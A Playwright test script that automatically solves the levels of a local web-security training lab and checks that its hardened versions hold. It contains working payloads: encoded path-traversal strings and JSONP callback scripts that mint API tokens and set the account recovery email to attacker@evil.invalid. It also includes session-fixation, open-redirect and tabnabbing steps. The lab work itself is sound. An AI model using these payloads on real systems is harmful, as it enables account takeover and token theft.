import assert from 'node:assert/strict';
import { chromium, request } from '@playwright/test';

const port = process.env.LAB_PORT ?? '57463';
const base = `http://localhost:${port}`;
const browser = await chromium.launch({ args: ['--no-sandbox'] });

try {
  const context = await browser.newContext();
  // Keep scripted solves out of the user's practice tracker.
  await context.addInitScript(() => localStorage.setItem('chainlab.tracking', 'off'));
  const page = await context.newPage();

  // Level 1 — path traversal reaches the internal API.
  await page.goto(`${base}/level1?doc=${encodeURIComponent('../internal/invoice-audit')}`);
  await page.waitForFunction(() => /LAB\{/.test(document.querySelector('#output').textContent));
  assert.match(await page.textContent('#log'), /\/api\/internal\/invoice-audit/);
  // The guide panel spots the revealed flag and marks the level complete.
  await page.waitForFunction(() => document.querySelector('#guide-solved:not([hidden])')?.textContent.includes('LAB{cspt-internal-api-read}'));
  console.log('level1 ok:', (await page.textContent('#output')).trim());

  // Level 2 — traversal into stored HTML executes in the app origin.
  await page.goto(`${base}/level2`);
  await page.fill('#template', '../notes/vendor-update');
  await page.click('#load');
  await page.waitForFunction(() => {
    const banner = document.querySelector('#xss-banner');
    return banner && !banner.hidden && /LAB\{/.test(banner.textContent);
  });
  console.log('level2 ok:', (await page.textContent('#xss-banner')).trim());

  // Level 3 — percent-encoded dots bypass the literal-`..` filter.
  await page.goto(`${base}/level3`);
  await page.fill('#doc', '%2e%2e/internal/diagnostics');
  await page.click('#load');
  await page.waitForFunction(() => /LAB\{/.test(document.querySelector('#output').textContent));
  console.log('level3 ok:', (await page.textContent('#output')).trim());

  // Level 4 — CSPT -> stored HTML XSS -> recovery-contact takeover.
  await page.goto(`${base}/level4`);
  await page.waitForSelector('#login-card:not([hidden]), #tool:not([hidden])');
  if (await page.isVisible('#login-card')) {
    await page.fill('#username', 'alice');
    await page.fill('#password', 'alice');
    await page.click('#login-submit');
    await page.waitForSelector('#tool:not([hidden])');
  }
  await page.fill('#card', '../notes/attacker-card');
  await page.click('#load-card');
  await page.waitForFunction(() => {
    const banner = document.querySelector('#xss-banner');
    return banner && !banner.hidden && /LAB\{/.test(banner.textContent);
  });
  const account = await page.evaluate(async () => (await fetch('/api/account')).json());
  assert.equal(account.recoveryEmail, 'attacker@evil.invalid');
  const xssText = await page.textContent('#xss-banner');
  assert.match(xssText, /document\.cookie: \[lab_theme=/);
  console.log('level4 ok:', xssText.trim());

  // Level 5 — allowlist + JSON + textContent + CSP.
  await page.goto(`${base}/level5`);
  await page.fill('#card', '../internal/invoice-audit');
  await page.click('#load');
  await page.waitForFunction(() => document.querySelector('#status').textContent.includes('Unknown card'));
  await page.fill('#card', 'standard');
  await page.click('#load');
  await page.waitForFunction(() => document.querySelector('#preview').textContent.includes('Standard card'));
  console.log('level5 ok: traversal blocked; allowlisted card renders as text');

  // Level 6 — session fixation via cookie planting from a sibling origin.
  await page.goto(`${base}/cookies`);
  await page.click('#reset');
  await page.waitForFunction(() => document.querySelector('#cookie-status').textContent.includes('reset'));
  const siblingBase = await page.evaluate(async () => (await (await fetch('/api/config')).json()).siblingOrigin);
  const sibling = await context.newPage();
  await sibling.goto(`${siblingBase}/`);
  await sibling.click('#plant');
  await page.fill('#cookie-username', 'alice');
  await page.fill('#cookie-password', 'alice');
  await page.click('#cookie-login');
  await page.waitForFunction(() => document.querySelector('#account-line').textContent.includes('alice'));
  await sibling.click('#check');
  await sibling.waitForFunction(() => document.querySelector('#check-result').textContent.includes('alice'));
  console.log('level6 ok:', (await sibling.textContent('#check-result')).trim());

  // Level 7 — rotation + __Host- cookie + server-side validation.
  await page.goto(`${base}/cookies/defended`);
  await page.click('#reset');
  await page.waitForFunction(() => document.querySelector('#cookie-status').textContent.includes('reset'));
  await sibling.click('#plant');
  await page.fill('#cookie-username', 'alice');
  await page.fill('#cookie-password', 'alice');
  await page.click('#cookie-login');
  await page.waitForFunction(() => document.querySelector('#account-line').textContent.includes('alice'));
  await page.waitForFunction(() => document.querySelector('#account-line').textContent.includes('__Host-lab_sid'));
  const cookies = await page.context().cookies(`${base}/`);
  const sessionCookie = cookies.find(cookie => cookie.name === '__Host-lab_sid');
  assert.ok(sessionCookie, 'defended login issues __Host-lab_sid');
  assert.equal(sessionCookie.httpOnly, true);
  assert.equal(sessionCookie.sameSite, 'Strict');
  assert.equal(sessionCookie.secure, true);
  await sibling.click('#check');
  await sibling.waitForFunction(() => document.querySelector('#check-result').textContent.includes('not authenticated'));
  console.log('level7 ok:', (await sibling.textContent('#check-result')).trim());

  // Level 8 — edge proxy blocks internal paths; double encoding bypasses it.
  const proxyBase = 'http://proxy:57465';
  await page.goto(`${proxyBase}/proxy`);
  await page.waitForFunction(() => document.querySelector('#identity').textContent.includes('edge proxy'));
  const blocked = await page.evaluate(async () => {
    const response = await fetch('/api/internal/proxy-secret');
    return { status: response.status, server: response.headers.get('server') };
  });
  assert.equal(blocked.status, 403);
  await page.fill('#doc', '%252e%252e/internal/proxy-secret');
  await page.click('#load');
  await page.waitForFunction(() => /LAB\{/.test(document.querySelector('#output').textContent));
  assert.match(await page.textContent('#log'), /server: nginx/);
  console.log('level8 ok:', (await page.textContent('#output')).trim());

  // Hardened H1 — encoded slashes pass both path checks.
  await page.goto(`${base}/hard1`);
  await page.waitForSelector('#login-card:not([hidden]), #tool:not([hidden])');
  if (await page.isVisible('#login-card')) {
    await page.fill('#username', 'alice');
    await page.fill('#password', 'alice');
    await page.click('#login-submit');
    await page.waitForSelector('#tool:not([hidden])');
  }
  await page.fill('#doc', '..%2finternal%2fhard-secret');
  await page.click('#load');
  await page.waitForFunction(() => /LAB\{/.test(document.querySelector('#output').textContent));
  console.log('hard1 ok:', (await page.textContent('#output')).trim());

  // Hardened H2 — CSP + same-origin JSONP script gadget.
  await page.goto(`${base}/hard2`);
  await page.waitForSelector('#tool:not([hidden])');
  const hard2Callback = "(async()=>{const f=await (await fetch('/api/lab/flags/hard2')).json();const b=document.getElementById('xss-banner');b.hidden=false;b.textContent='Script executed — '+f.flag;})()//";
  await page.fill('#widget', `..%2f..%2fapi%2fhard2%2fjsonp?cb=${encodeURIComponent(hard2Callback)}`);
  await page.click('#load-widget');
  await page.waitForFunction(() => {
    const banner = document.querySelector('#xss-banner');
    return banner && !banner.hidden && /LAB\{/.test(banner.textContent);
  });
  console.log('hard2 ok:', (await page.textContent('#xss-banner')).trim());

  // Hardened H3 — modern endpoint re-auth holds; the legacy route does not.
  await page.goto(`${base}/hard3`);
  await page.waitForSelector('#tool:not([hidden])');
  const modernStatus = await page.evaluate(async () => {
    const response = await fetch('/api/account/recovery-v2', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ recoveryEmail: 'modern@example.invalid' }),
    });
    return response.status;
  });
  assert.equal(modernStatus, 403);
  const hard3Callback = "(async()=>{const r=await fetch('/api/account/recovery-legacy',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({recoveryEmail:'attacker@evil.invalid'})});const d=await r.json();const b=document.getElementById('xss-banner');b.hidden=false;b.textContent='Legacy endpoint used → '+d.recoveryEmail+' — '+d.flag;})()//";
  await page.fill('#widget', `..%2f..%2fapi%2fhard3%2fjsonp?cb=${encodeURIComponent(hard3Callback)}`);
  await page.click('#load-widget');
  await page.waitForFunction(() => {
    const banner = document.querySelector('#xss-banner');
    return banner && !banner.hidden && /LAB\{/.test(banner.textContent);
  });
  const hardAccount = await page.evaluate(async () => (await fetch('/api/account')).json());
  assert.equal(hardAccount.recoveryEmail, 'attacker@evil.invalid');
  console.log('hard3 ok:', (await page.textContent('#xss-banner')).trim());

  // Level 9 — COOP isolation depends on the response; traversal selects a legacy route.
  await page.goto(`${base}/coop`);
  await page.waitForSelector('#support-token');
  const openerToken = (await page.textContent('#support-token')).trim();

  await page.fill('#channel', 'chat');
  const [isolatedHelp] = await Promise.all([
    context.waitForEvent('page'),
    page.click('#open-help'),
  ]);
  await isolatedHelp.waitForLoadState();
  await isolatedHelp.waitForFunction(() => document.querySelector('#coop-check').textContent.includes('isolated'));
  assert.equal(await isolatedHelp.evaluate(() => window.opener === null), true);
  await isolatedHelp.close();

  await page.fill('#channel', '..%2fcompat%2fhelp');
  const [legacyHelp] = await Promise.all([
    context.waitForEvent('page'),
    page.click('#open-help'),
  ]);
  await legacyHelp.waitForLoadState();
  await legacyHelp.waitForFunction(() => document.querySelector('#coop-check').textContent.includes('window.opener is available'));
  await page.waitForFunction(() => document.querySelector('#coop-status').textContent.includes('LAB{cspt-coop-opener}'));
  const coopStatus = await page.textContent('#coop-status');
  assert.ok(coopStatus.includes(openerToken), 'the popup read the opener token');
  assert.equal(await legacyHelp.evaluate(() => window.opener !== null), true);
  await legacyHelp.close();
  console.log('level9 ok:', coopStatus.trim());

  // Level 10 — open redirect chained through the viewer into XSS.
  await page.goto(`${base}/level10`);
  const redirectTarget = 'http://localhost:57464/evil-html';
  await page.fill('#doc', `..%2fredirect?url=${encodeURIComponent(redirectTarget)}`);
  await page.click('#load');
  await page.waitForFunction(() => {
    const banner = document.querySelector('#xss-banner');
    return banner && !banner.hidden && /LAB\{cspt-open-redirect-xss\}/.test(banner.textContent);
  });
  assert.match(await page.textContent('#log'), /evil-html/);
  console.log('level10 ok:', (await page.textContent('#xss-banner')).trim());

  // Harbor SaaS — cross-tenant read and CSPT -> script gadget -> token takeover.
  const saasBase = 'http://localhost:57466';
  await page.goto(`${saasBase}/login`);
  await page.fill('#username', 'alice');
  await page.fill('#password', 'alice');
  await page.click('#login-submit');
  await page.waitForFunction(() => document.querySelector('#view h1')?.textContent === 'Dashboard');

  const globexDoc = encodeURIComponent('..%2fv1%2Forgs%2Fglobex%2Fdocuments%2Fdoc_2001');
  await page.goto(`${saasBase}/?view=documents&doc=${globexDoc}`);
  await page.waitForFunction(() => document.querySelector('#view').textContent.includes('Globex — M&A draft'));
  console.log('harbor cross-tenant ok');

  const saasCallback = "(async()=>{const t=await fetch('/api/settings/tokens',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({name:'xss'})}).then(r=>r.json());const r=await fetch('/api/v1/settings/recovery',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({recoveryEmail:'attacker@evil.invalid'})}).then(x=>x.json());window.__harborToken=t.token;const b=document.getElementById('xss-banner');if(b){b.hidden=false;b.textContent='XSS · token '+t.token+' · recovery '+r.recoveryEmail;}})()//";
  const harborWidget = encodeURIComponent(`..%2fv1%2Flegacy%2Fjsonp.js?cb=${encodeURIComponent(saasCallback)}`);
  await page.goto(`${saasBase}/?view=integrations&widget=${harborWidget}`);
  await page.waitForFunction(() => window.__harborToken);
  const harborToken = await page.evaluate(() => window.__harborToken);
  assert.match(harborToken, /^hrb_/);
  const anonymous = await request.newContext();
  const tokenMe = await anonymous.get(`${saasBase}/api/v1/me`, {
    headers: { Authorization: `Bearer ${harborToken}` },
  });
  assert.equal(tokenMe.status(), 200);
  assert.equal((await tokenMe.json()).username, 'alice');
  await anonymous.dispose();
  const harborSettings = await page.evaluate(async () => (await fetch('/api/settings')).json());
  assert.equal(harborSettings.recoveryEmail, 'attacker@evil.invalid');
  console.log('harbor token takeover ok:', (await page.textContent('#xss-banner')).trim());

  // Harbor v1 — CSPT to the legacy redirect, then reverse tabnabbing via the share preview.
  const tabnabTarget = 'http://localhost:57464/tabnab';
  const sharePayload = `..%2fv1%2Flegacy%2Fredirect?url=${encodeURIComponent(tabnabTarget)}`;
  await page.goto(`${saasBase}/?view=documents&share=${encodeURIComponent(sharePayload)}`);
  const [sharePopup] = await Promise.all([
    page.context().waitForEvent('page'),
    page.click('#open-share'),
  ]);
  await page.waitForURL(/\/tabnapped/);
  await page.waitForFunction(() => document.body.textContent.includes('LAB{harbor-open-redirect-tabnabbing}'));
  await sharePopup.close();
  console.log('harbor redirect tabnabbing ok');

  // Harbor v2 — the workspace fix is applied and shown before login.
  const v2Context = await browser.newContext();
  const v2 = await v2Context.newPage();
  await v2.goto(`${saasBase}/login`);
  await v2.selectOption('#version', '2');
  await v2.waitForFunction(() => document.querySelector('#version-notes').textContent.includes('session workspace'));
  await v2.fill('#username', 'alice');
  await v2.fill('#password', 'alice');
  await v2.click('#login-submit');
  await v2.waitForFunction(() => document.querySelector('#view h1')?.textContent === 'Dashboard');
  await v2.goto(`${saasBase}/?view=documents&doc=${globexDoc}`);
  await v2.waitForFunction(() => document.querySelector('#view').textContent.includes('Document unavailable'));
  assert.equal((await v2.textContent('#view')).includes('Globex — M&A draft'), false);
  await v2Context.close();
  console.log('harbor v2 workspace fix ok');

  // Harbor v3 — widget allowlist, JSONP disabled, token creation needs re-auth.
  const v3Context = await browser.newContext();
  const v3 = await v3Context.newPage();
  await v3.goto(`${saasBase}/login`);
  await v3.selectOption('#version', '3');
  await v3.waitForFunction(() => document.querySelector('#version-notes').textContent.includes('allowlisted'));
  await v3.fill('#username', 'alice');
  await v3.fill('#password', 'alice');
  await v3.click('#login-submit');
  await v3.waitForFunction(() => document.querySelector('#view h1')?.textContent === 'Dashboard');
  const v3TokenStatus = await v3.evaluate(async () => (await fetch('/api/settings/tokens', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ name: 'v3' }),
  })).status);
  assert.equal(v3TokenStatus, 403);
  const v3JsonpStatus = await v3.evaluate(async () => (await fetch('/api/v1/legacy/jsonp.js?cb=cb')).status);
  assert.equal(v3JsonpStatus, 403);
  const v3RedirectStatus = await v3.evaluate(async () => (await fetch(
    '/api/v1/legacy/redirect?url=' + encodeURIComponent('http://localhost:57464/tabnab'),
  )).status);
  assert.equal(v3RedirectStatus, 400);
  await v3.goto(`${saasBase}/?view=integrations&widget=${harborWidget}`);
  await v3.waitForFunction(() => document.querySelector('#widget-status')?.textContent.includes('Unknown integration'));
  assert.equal(await v3.evaluate(() => window.__harborToken), undefined);
  await v3Context.close();
  console.log('harbor v3 fixes ok');

  // Fixes guide renders.
  await page.goto(`${base}/fixes`);
  const fixes = await page.textContent('main');
  assert.match(fixes, /always rotate/i);
  assert.match(fixes, /HttpOnly/);
  console.log('fixes page ok');

  console.log('all levels verified');
} finally {
  await browser.close();
}
